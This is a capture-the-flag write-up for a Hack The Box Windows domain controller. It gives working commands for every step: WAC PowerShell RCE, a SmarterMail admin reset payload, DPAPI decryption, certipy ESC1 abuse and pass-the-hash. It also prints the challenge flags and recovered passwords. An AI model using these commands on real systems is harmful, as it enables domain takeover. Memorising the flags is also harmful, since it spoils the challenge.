# DanglingTree (HTB) — Solution Summary

- **Target:** 10.129.31.53 — `dc.danglingtree.htb` / `danglingtree.htb` (DANGLINGTREE)
- **OS:** Windows Server 2025 (build 26100), Domain Controller + AD CS + WAC + SmarterMail
- **Difficulty:** Medium/Hard (Season 11)
- **Result:** Domain Admin / SYSTEM

## Flags

| Flag | Value |
|------|-------|
| user.txt (noah.b) | `7b2147be7e6357790ca28608e1da886b` |
| root.txt (Administrator) | `70f852d4d0224d29318645bc9c761430` |

## Attack chain

1. **Guest SMB → IT share → RoE PDF**
   - `smbclient -N -L //10.129.31.53/` → readable `IT` share
   - `IT\Security\DanglingTree_RoE_Assessment.pdf` contained:
     - `anderson.w : R3dT3am@Acc3ss#01`

2. **Windows Admin Center RCE (CVE-2026-26119)**
   - WAC on `https://10.129.31.53:6600`.
   - Login flow: `POST /api/user/key` (get RSA JWK) → RSA-OAEP-SHA256 encrypt
     `{"username","password","csrf"}` → `POST /api/user/login`.
   - RBAC blocks the UI, but `POST /api/services/WinREST/PowerShell/nodes/dc.danglingtree.htb/invokeCommand`
     executes PowerShell as `danglingtree\anderson.w`, e.g. `whoami` → `danglingtree\anderson.w`.

3. **SmarterMail unauthenticated sysadmin reset (CVE-2026-23760)**
   - SmarterMail listens on `0.0.0.0:17017` but is firewalled externally; driven through WAC.
   - `POST http://127.0.0.1:17017/api/v1/auth/force-reset-password`
     body: `{"IsSysAdmin":"true","OldPassword":"whatever","Username":"svc_mail","NewPassword":"DangleMail@2026!","ConfirmPassword":"DangleMail@2026!"}`
   - Result: `success:true`; logged in as SmarterMail PrimarySysAdmin `svc_mail`.

4. **Backup mail domain → noah.b password**
   - Detached live `danglingtree.htb`, attached `C:\SmarterMail\Domains\danglingtree.htb.bak`, renamed
     the attached domain back to `danglingtree.htb`.
   - `POST /api/v1/settings/domain/show-password/` with
     `{"token":"<access token>","emailAddress":"noah.b@danglingtree.htb"}` →
     `noah.b : RiverDragon#Storm25`

5. **Lateral movement to noah.b + user flag**
   - Uploaded RunasCs and ran commands as `noah.b`.
   - `C:\Users\noah.b\Desktop\user.txt` → **user flag**.

6. **DPAPI pivot → alex.o**
   - `cmdkey /list` showed a stored credential for `alex.o` (target `PC01.danglingtree.htb`).
   - Exfiltrated:
     - `%APPDATA%\Microsoft\Credentials\57FFB67D684C67F09E7153B9C7CC3940`
     - `%APPDATA%\Microsoft\Protect\S-1-5-21-4220238332-57023728-1129110646-1602\f53fcaba-f057-48e8-8f92-0180d274bf0f`
   - `impacket-dpapi masterkey -file mk.bin -sid ...-1602 -password 'RiverDragon#Storm25'`
     → key `0x7120d9adb3b8...`
   - `impacket-dpapi credential -file cred.bin -key 0x7120...`
     → `alex.o : SunsetMountainPeak@2025`

7. **ForceChangePassword `alex.o` → `jake.h`**
   - `rpcclient -U 'danglingtree.htb/alex.o%SunsetMountainPeak@2025' 10.129.31.53 -c 'setuserinfo2 jake.h 23 "Q7#vLm2!pXr9@Tk"'`
   - `jake.h` is in `Template_Editors`, `DevOps_PKI`, `Helpdesk_Cert_Support`.

8. **Dangling CA template → ESC1 → Administrator**
   - CA `danglingtree-DC-CA` publishes `RemoteAccessVPN`, `EmployeeAuthTemplate`,
     `VPNUserTemplate` even though the AD objects do not exist.
   - `jake.h` has `CreateChild` on `CN=Certificate Templates` and `CN=OID`.
   - Recreated `CN=RemoteAccessVPN` via Metasploit
     `auxiliary/admin/ldap/ad_cs_cert_template` with the shipped `esc1_template.yaml`
     (`msPKI-Certificate-Name-Flag=1`, Auth Users full control).
   - Certipy confirmed ESC1, Client Authentication, EnrolleeSuppliesSubject.
   - Requested an Administrator certificate:
     ```
     certipy req -u jake.h@danglingtree.htb -p 'Q7#vLm2!pXr9@Tk' \
       -dc-ip 10.129.31.53 -dc-host dc.danglingtree.htb -target dc.danglingtree.htb \
       -ca danglingtree-DC-CA -template RemoteAccessVPN \
       -upn administrator@danglingtree.htb \
       -sid S-1-5-21-4220238332-57023728-1129110646-500
     ```
   - PKINIT (clock skew handled with `faketime '+6 hours 58 minutes 36 seconds'`):
     ```
     certipy auth -pfx administrator.pfx -dc-ip 10.129.31.53 \
       -domain danglingtree.htb -username administrator
     ```
     → Administrator NT hash `8cacb3a97e460c65d105ca7cd9913925`

9. **Pass-the-Hash → root**
   - `impacket-wmiexec -hashes 'aad3b435b51404eeaad3b435b51404ee:8cacb3a97e460c65d105ca7cd9913925' administrator@10.129.31.53`
   - `C:\Users\Administrator\Desktop\root.txt` → **root flag**.

## Credentials collected

| Account | Secret |
|---------|--------|
| anderson.w | `R3dT3am@Acc3ss#01` |
| svc_mail (SmarterMail sysadmin) | `DangleMail@2026!` (set by us) |
| noah.b | `RiverDragon#Storm25` |
| alex.o | `SunsetMountainPeak@2025` |
| jake.h | `Q7#vLm2!pXr9@Tk` (set by us via SAMR) |
| Administrator | NT hash `8cacb3a97e460c65d105ca7cd9913925` |

## Notes / cleanup

- The sandbox clock resets between shell invocations; PKINIT was run with `faketime` in one command.
- Machine state was modified: SmarterMail domain switched to the `.bak` store, `jake.h` password changed,
  and `CN=RemoteAccessVPN` template created. Reset the HTB machine to restore the original state.
